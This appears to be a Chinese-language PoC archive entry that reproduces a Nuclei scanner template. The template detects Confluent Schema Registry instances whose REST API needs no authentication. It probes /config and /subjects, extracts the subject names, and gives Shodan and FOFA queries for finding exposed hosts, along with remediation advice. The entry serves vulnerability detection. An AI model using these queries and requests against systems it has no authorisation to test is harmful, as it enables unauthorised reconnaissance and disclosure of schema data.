---
title: 'confluent-schema-registry-unauth: Confluent Schema Registry - Unauthenticated API Access'
cve: ''
severity: 高危
type: ''
vendor: confluent
product: schema_registry
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/confluent-schema-registry-unauth.yaml
biupoc_url: https://poc.biu.life/ti/foPVDuGZ5r4SgACXyOTQTDkAeVpR7WvVqMBj7UGb8jQtlPSfmpXboexWNxcPPWyDlHU0n4d3jGoxGw9PAzyjIHifbZIdFvrzbGtyzLPgu5kyRW00Be3SMANqZjFnwg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/confluent-schema-registry-unauth.yaml
---

# confluent-schema-registry-unauth: Confluent Schema Registry - Unauthenticated API Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/foPVDuGZ5r4SgACXyOTQTDkAeVpR7WvVqMBj7UGb8jQtlPSfmpXboexWNxcPPWyDlHU0n4d3jGoxGw9PAzyjIHifbZIdFvrzbGtyzLPgu5kyRW00Be3SMANqZjFnwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：schema_registry
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

Confluent Schema Registry contains a missing authentication caused by authentication.method defaulting to NONE on the REST API, letting remote attackers read, register and delete Kafka topic schemas and change compatibility settings.

## PoC

```yaml
id: confluent-schema-registry-unauth

info:
  name: Confluent Schema Registry - Unauthenticated API Access
  author: s4e-io
  severity: high
  description: |
    Confluent Schema Registry contains a missing authentication caused by authentication.method defaulting to NONE on the REST API, letting remote attackers read, register and delete Kafka topic schemas and change compatibility settings.
  impact: |
    Attackers can read and change Kafka schemas, leading to data model disclosure and broken producers and consumers.
  remediation: |
    Set authentication.method to BASIC or use mTLS, and restrict network access to the Schema Registry listener.
  reference:
    - https://docs.confluent.io/platform/current/schema-registry/security/index.html
    - https://docs.confluent.io/platform/current/schema-registry/develop/api.html
    - https://github.com/confluentinc/rest-utils/blob/v7.9.1/core/src/main/java/io/confluent/rest/RestConfig.java
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L
    cvss-score: 7.3
    cwe-id: CWE-306
  metadata:
    max-request: 2
    verified: true
    vendor: confluent
    product: schema_registry
    shodan-query: "application/vnd.schemaregistry.v1+json"
    fofa-query: header="application/vnd.schemaregistry.v1+json"
  tags: confluent,schema-registry,kafka,exposure,misconfig

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /config HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"compatibilityLevel\"\\s*:\\s*\"(NONE|BACKWARD|FORWARD|FULL)(_TRANSITIVE)?\"", body)'
          - 'contains(content_type, "application/vnd.schemaregistry")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        GET /subjects HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'regex("\\[\\s*(\"|\\])", body)'
          - 'contains(content_type, "application/vnd.schemaregistry")'
          - 'status_code == 200'
        condition: and

    extractors:
      - type: json
        part: body
        json:
          - '.[]'
# digest: 4a0a0047304502201efd84f2849ac4c13e8054ca3cf48049372bc32e353df4249341d4caec4312b70221009d344c22ddcc077e6004a570ccce5fcf6585e339857d6fe17f16e71452616bee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_confluent-schema-registry-unauth-confluent-schema-registry-unauthenticated-api-access.yaml`](../../pocs/2026/2026_confluent-schema-registry-unauth-confluent-schema-registry-unauthenticated-api-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/confluent-schema-registry-unauth.yaml
